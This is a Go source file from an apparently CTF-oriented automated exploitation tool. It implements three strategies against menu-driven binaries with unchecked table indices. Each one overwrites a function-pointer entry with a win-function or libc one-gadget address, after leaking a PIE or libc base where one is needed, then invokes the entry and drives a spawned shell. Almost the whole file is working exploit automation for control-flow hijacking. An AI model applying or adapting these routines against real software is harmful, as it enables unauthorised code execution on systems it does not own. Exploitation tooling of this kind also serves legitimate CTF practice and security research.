package solve

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/MoriartyPuth/PwnProbes/internal/execution"
	"github.com/MoriartyPuth/PwnProbes/internal/runner"
)

// Tier 2: the out-of-bounds-index (array/function-pointer-table) class — the HTB
// `last_call` shape. A menu keeps a table of entries and exposes two index-driven
// actions whose index is not bounds-checked: a *set* that writes an
// attacker-supplied value into table[index], and a *call* that invokes
// table[index] as a function pointer. Overwriting an entry with a win function
// and then calling that index redirects execution — a WRITE primitive composed
// into CONTROL, with no overflow and no leak.
//
// This first increment is the no-leak, non-PIE core: the win function has a fixed
// address, so the value written is a known constant. It drives the menu
// prompt-agnostically (like the heap strategy) but sends the overwrite value as a
// *number* — these allocators store an integer the program later treats as a
// pointer, not raw buffer bytes — trying both decimal and hex encodings. The
// leak-driven variant (OOB *read* to recover a base, then a rebased write — the
// full PIE/libc `last_call`) is the next increment; so are negative-index-only
// reaches that need a disclosed base.

// Prompt classifiers local to this strategy. They are deliberately separate from
// the heap strategy's classifyPrompt: here a "value"/"address" prompt wants a
// numeric pointer, not the raw bytes heap's roleData sends, so sharing the heap
// classifier would mis-drive one of the two.
var (
	oobValuePromptRe = regexp.MustCompile(`(?i)value|address|\baddr\b|pointer|\bptr\b|\bhex\b|func|handler|callback|what`)
	oobIndexPromptRe = regexp.MustCompile(`(?i)index|\bidx\b|slot|which|\bentry\b|position|\bno\b|number`)
)

type oobRole int

const (
	oobUnknown oobRole = iota
	oobIndex
	oobValue
)

// classifyOOBPrompt maps a freshly read sub-prompt to the field it asks for.
// Value is checked before index so "address" wins over a trailing "no". A menu
// reappearing (two or more numbered option lines) is reported unknown so the
// caller stops feeding the current action.
func classifyOOBPrompt(text string) oobRole {
	if len(menuLineRe.FindAllStringSubmatch(text, -1)) >= 2 {
		return oobUnknown
	}
	tail := lastPromptLine(text)
	switch {
	case oobValuePromptRe.MatchString(tail):
		return oobValue
	case oobIndexPromptRe.MatchString(tail):
		return oobIndex
	}
	return oobUnknown
}

// oobMenu maps the actions the index chains need: a set-by-index (write) and a
// call-by-index (invoke) are required; a read-by-index (disclose a table entry)
// is optional and is what the leak-driven PIE variant consumes.
type oobMenu struct {
	set, call, read int
}

// inferOOBMenu reads the menu banner and maps a set-by-index (writes a value into
// a table entry), a call-by-index (invokes a table entry), and — when present — a
// read-by-index (prints a table entry) action.
func inferOOBMenu(text string) (oobMenu, bool) {
	labels := map[int]string{}
	for _, m := range menuLineRe.FindAllStringSubmatch(text, -1) {
		if n, err := strconv.Atoi(m[1]); err == nil {
			labels[n] = strings.TrimSpace(m[2])
		}
	}
	m := oobMenu{
		set:  keywordOption(labels, "set", "store", "write", "edit", "register", "update", "modify", "assign", "put", "add", "save"),
		call: keywordOption(labels, "call", "invoke", "run", "trigger", "exec", "use", "go", "jump", "fire"),
		read: keywordOption(labels, "show", "print", "read", "view", "get", "display", "dump", "peek", "leak", "inspect"),
	}
	return m, m.set >= 0 && m.call >= 0 && m.set != m.call
}

// oobIndexControlStrategy infers the menu and tries, for each candidate table
// index and win function, to overwrite the entry with the win address and then
// call that index. Non-PIE 64-bit only (the win address must be fixed); no leak.
func (s *solver) oobIndexControlStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status == "enabled" {
		return false, nil
	}
	wins := orderedWinFunctions(bin)
	if len(wins) == 0 {
		return false, nil
	}

	// Infer the menu once.
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	banner := string(conn.RecvUntilIdle(s.idle()))
	conn.Close()
	cleanup()
	menu, ok := inferOOBMenu(banner)
	if !ok {
		s.report.Limitations = append(s.report.Limitations, "no index-driven set/call table menu inferred; oob_index_control skipped")
		return false, nil
	}

	// In-bounds entries first, then small out-of-bounds indices that reach an
	// adjacent function pointer / GOT-style slot. Bounded so the strategy stays
	// within its attempt budget on an unresponsive target.
	indices := []int{0, 1, 2, 3, 4, 5, 6, 7, -1, -2, -3}
	attempts := 0
	for _, w := range wins {
		for _, idx := range indices {
			for _, hexVal := range []bool{false, true} {
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxChainAttempt {
					s.report.Limitations = append(s.report.Limitations, "oob_index_control: exhausted the attempt budget without a write+call that recovered the flag")
					return false, nil
				}
				attempts++
				done, err := s.oobWriteThenCall(ctx, menu, idx, w.addr, hexVal)
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// oobWriteThenCall is one composed attempt: set table[index] = win (step 1, the
// WRITE), then call index (step 2, CONTROL — the program invokes win). The value
// is sent as a number, decimal or hex per hexVal.
func (s *solver) oobWriteThenCall(ctx context.Context, m oobMenu, index int, win uint64, hexVal bool) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	var tr strings.Builder
	value := strconv.FormatUint(win, 10)
	if hexVal {
		value = fmt.Sprintf("%#x", win)
	}

	s.oobAct(conn, &tr, m.set, index, value, true)  // table[index] = win
	s.oobAct(conn, &tr, m.call, index, "", false)   // call table[index] == win
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))
	_ = conn.Send([]byte(driveShell)) // in case win spawns a shell
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))

	out := tr.String()
	cands := s.ex.Find(out, []byte("oob-index-marker"), "session")
	note := fmt.Sprintf("oob index write->call: table[%d]=%#x (%s), then call", index, win, valueEnc(hexVal))
	return s.finalize("oob_index_control", note, []byte(value), runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}

func valueEnc(hexVal bool) string {
	if hexVal {
		return "hex"
	}
	return "decimal"
}

// oobAct sends a menu choice and answers up to a few index/value sub-prompts by
// role. wantValue is whether this action writes a value (set) or only an index
// (call). Shared by the no-leak and the leak-driven PIE chains.
func (s *solver) oobAct(conn execution.Session, tr *strings.Builder, choice, index int, value string, wantValue bool) {
	tr.WriteString(string(conn.RecvUntilIdle(s.idle()))) // prompt/menu before the choice
	_ = conn.Send([]byte(strconv.Itoa(choice) + "\n"))
	for f := 0; f < 4; f++ {
		p := string(conn.RecvUntilIdle(s.idle()))
		tr.WriteString(p)
		switch classifyOOBPrompt(p) {
		case oobIndex:
			_ = conn.Send([]byte(strconv.Itoa(index) + "\n"))
			if !wantValue {
				return // call/read: the index is the only field; output/invocation follows
			}
		case oobValue:
			_ = conn.Send([]byte(value + "\n"))
			return // value is the terminal field of a set
		default:
			return // menu reappeared or no further prompt; action complete
		}
	}
}

// oobReadAt performs a read-by-index action and returns the text the program
// disclosed (the captured table entry), which the caller fingerprints into a
// base. It is an index-only action, so it is driven like a call and the disclosed
// value is the read that follows.
func (s *solver) oobReadAt(conn execution.Session, tr *strings.Builder, readChoice, index int) string {
	s.oobAct(conn, tr, readChoice, index, "", false)
	out := string(conn.RecvUntilIdle(s.idle()))
	tr.WriteString(out)
	return out
}

// chainLeakOOBPieControlStrategy solves the full PIE `last_call` shape without a
// format string: an index-driven table of function pointers with read, set, and
// call actions, all unchecked. It reads a table entry to leak a binary code
// pointer, fingerprints it against the target's own symbols to recover the PIE
// base (shared with the Tier-1 chains via pieBaseFor), then writes the rebased
// win address into the entry and calls it — an OOB READ composed into a leak, and
// an OOB WRITE composed into CONTROL. 64-bit PIE only; it needs the menu's
// optional read action and at least one win function.
func (s *solver) chainLeakOOBPieControlStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status != "enabled" {
		return false, nil
	}
	wins := orderedWinFunctions(bin)
	if len(wins) == 0 {
		return false, nil
	}
	syms := binarySymbolOffsets(s.path)
	if len(syms) == 0 {
		return false, nil
	}

	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	banner := string(conn.RecvUntilIdle(s.idle()))
	conn.Close()
	cleanup()
	menu, ok := inferOOBMenu(banner)
	if !ok || menu.read < 0 {
		s.report.Limitations = append(s.report.Limitations, "no index-driven read/set/call table menu inferred; oob_index_pie_control skipped")
		return false, nil
	}

	indices := []int{0, 1, 2, 3, 4, 5, 6, 7, -1, -2, -3}
	attempts := 0
	for _, w := range wins {
		winOff, haveOff := syms[w.name]
		if !haveOff {
			continue // need the win function's image offset to rebase it
		}
		for _, idx := range indices {
			for _, hexVal := range []bool{false, true} {
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxChainAttempt {
					s.report.Limitations = append(s.report.Limitations, "oob_index_pie_control: exhausted the attempt budget without a leak+write+call that recovered the flag")
					return false, nil
				}
				attempts++
				done, err := s.oobPieLeakWriteCall(ctx, menu, idx, winOff, hexVal, syms)
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// oobPieLeakWriteCall is one composed attempt: read table[index] to leak a code
// pointer and establish the PIE base (step 1), write the rebased win into
// table[index] (step 2, the WRITE), then call index (step 3, CONTROL — the
// program invokes the rebased win).
func (s *solver) oobPieLeakWriteCall(ctx context.Context, m oobMenu, index int, winOff uint64, hexVal bool, syms map[string]uint64) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	var tr strings.Builder
	leakOut := s.oobReadAt(conn, &tr, m.read, index)
	base, ok := s.pieBaseFor(parseLeaks(leakOut), syms, "oob_index_pie_control") // establishes/reuses PIE base
	if !ok {
		return false, nil
	}
	win := base + winOff
	value := strconv.FormatUint(win, 10)
	if hexVal {
		value = fmt.Sprintf("%#x", win)
	}

	s.oobAct(conn, &tr, m.set, index, value, true) // table[index] = rebased win
	s.oobAct(conn, &tr, m.call, index, "", false)  // call table[index] == win
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))
	_ = conn.Send([]byte(driveShell))
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))

	out := tr.String()
	cands := s.ex.Find(out, []byte("oob-pie-marker"), "session")
	note := fmt.Sprintf("oob pie leak->write->call: read table[%d] -> pie_base=%#x, write %#x (%s), call", index, base, win, valueEnc(hexVal))
	return s.finalize("oob_index_pie_control", note, []byte(value), runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}

// one-gadget follow-on. When a PIE last_call target has no in-binary win, an
// argument-less indirect call cannot reach system("/bin/sh") (there is no way to
// set the argument). The one reliable arg-less path is a libc *one-gadget*: an
// address in libc that execve("/bin/sh", ...) when its register/stack constraints
// hold. So this strategy leaks a *libc* pointer through the OOB read (not a
// binary pointer — fingerprinted against libc symbols), recovers the libc base,
// and writes a rebased one-gadget into the called entry, trying each candidate.
//
// one-gadget offsets come from the external `one_gadget` tool (PWNPROBE_ONE_GADGET
// to select the binary, else `one_gadget` on PATH), exactly as angr_logic depends
// on an external angr. When the tool or a usable libc is absent the strategy
// skips with a recorded limitation rather than guessing offsets.

const oneGadgetTimeout = 20 * time.Second

func oneGadgetBinary() string {
	if p := os.Getenv("PWNPROBE_ONE_GADGET"); p != "" {
		return p
	}
	return "one_gadget"
}

// oneGadgetOffsets runs `one_gadget --raw <libc>` and parses the space-separated
// gadget offsets (each an offset from the libc base). It returns false when the
// tool is unavailable or produces nothing usable.
func (s *solver) oneGadgetOffsets(ctx context.Context, libcPath string) ([]uint64, bool) {
	bin := oneGadgetBinary()
	if _, err := exec.LookPath(bin); err != nil {
		return nil, false
	}
	runCtx, cancel := context.WithTimeout(ctx, oneGadgetTimeout)
	defer cancel()
	out, err := exec.CommandContext(runCtx, bin, "--raw", libcPath).Output()
	if err != nil {
		return nil, false
	}
	return parseOneGadgetRaw(string(out)), true
}

// parseOneGadgetRaw turns `one_gadget --raw` output (whitespace-separated offsets,
// decimal or 0x-hex) into a de-duplicated offset list, dropping implausibly small
// values.
func parseOneGadgetRaw(out string) []uint64 {
	var offs []uint64
	seen := map[uint64]bool{}
	for _, tok := range strings.Fields(out) {
		v, err := strconv.ParseUint(tok, 0, 64)
		if err != nil || v < 0x1000 || seen[v] {
			continue
		}
		seen[v] = true
		offs = append(offs, v)
	}
	return offs
}

// chainOOBOneGadgetStrategy solves a PIE last_call with no in-binary win: it leaks
// a libc pointer via the OOB read, recovers the libc base, and writes a rebased
// one-gadget into the called entry. 64-bit PIE only; needs the menu's read action,
// a resolvable libc, and the external one_gadget tool.
func (s *solver) chainOOBOneGadgetStrategy(ctx context.Context) (bool, error) {
	bin := s.report.Binary
	if bin.Bits != 64 || bin.Protections["pie"].Status != "enabled" {
		return false, nil
	}
	lp, ok := libcPath(s.path, s.libc)
	if !ok {
		s.report.Limitations = append(s.report.Limitations, "oob_index_one_gadget: no libc available to resolve one-gadget offsets; skipped")
		return false, nil
	}
	libcSyms := s.libcSymbols()
	if len(libcSyms) == 0 {
		return false, nil
	}
	gadgets, haveTool := s.oneGadgetOffsets(ctx, lp)
	if !haveTool {
		s.report.Limitations = append(s.report.Limitations, "oob_index_one_gadget: the one_gadget tool is unavailable (set PWNPROBE_ONE_GADGET or install it); skipped")
		return false, nil
	}
	if len(gadgets) == 0 {
		return false, nil
	}

	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	banner := string(conn.RecvUntilIdle(s.idle()))
	conn.Close()
	cleanup()
	menu, ok := inferOOBMenu(banner)
	if !ok || menu.read < 0 {
		s.report.Limitations = append(s.report.Limitations, "no index-driven read/set/call table menu inferred; oob_index_one_gadget skipped")
		return false, nil
	}

	indices := []int{0, 1, 2, 3, 4, 5, 6, 7, -1, -2, -3, -4}
	attempts := 0
	for _, idx := range indices {
		for _, g := range gadgets {
			for _, hexVal := range []bool{false, true} {
				if err := ctx.Err(); err != nil {
					return false, err
				}
				if attempts >= maxChainAttempt {
					s.report.Limitations = append(s.report.Limitations, "oob_index_one_gadget: exhausted the attempt budget without a leak+one-gadget that recovered the flag")
					return false, nil
				}
				attempts++
				done, err := s.oobOneGadgetWriteCall(ctx, menu, idx, g, hexVal, libcSyms)
				if err != nil || done {
					return done, err
				}
			}
		}
	}
	return false, nil
}

// oobOneGadgetWriteCall is one composed attempt: read table[index] to leak a libc
// pointer and establish the libc base (step 1), write the rebased one-gadget into
// table[index] (step 2), then call index (step 3 — the program jumps to the
// gadget, which execs a shell when its constraints hold).
func (s *solver) oobOneGadgetWriteCall(ctx context.Context, m oobMenu, index int, gadgetOff uint64, hexVal bool, libcSyms map[string]uint64) (bool, error) {
	conn, cleanup, err := s.open(ctx)
	if err != nil {
		return false, err
	}
	defer cleanup()
	defer conn.Close()

	var tr strings.Builder
	leakOut := s.oobReadAt(conn, &tr, m.read, index)
	base, ok := s.libcBaseFor(parseLeaks(leakOut), libcSyms, "oob_index_one_gadget") // only a genuine libc pointer resolves
	if !ok {
		return false, nil
	}
	gadget := base + gadgetOff
	value := strconv.FormatUint(gadget, 10)
	if hexVal {
		value = fmt.Sprintf("%#x", gadget)
	}

	s.oobAct(conn, &tr, m.set, index, value, true) // table[index] = one-gadget
	s.oobAct(conn, &tr, m.call, index, "", false)  // call table[index] -> gadget
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))
	_ = conn.Send([]byte(driveShell))
	tr.WriteString(string(conn.RecvUntilIdle(s.idle())))

	out := tr.String()
	cands := s.ex.Find(out, []byte("oob-onegadget-marker"), "session")
	note := fmt.Sprintf("oob one-gadget leak->write->call: read table[%d] -> libc_base=%#x, one_gadget=%#x (%s), call", index, base, gadget, valueEnc(hexVal))
	return s.finalize("oob_index_one_gadget", note, []byte(value), runner.Result{Outcome: "session", ExitCode: -1, Stdout: out}, cands), nil
}
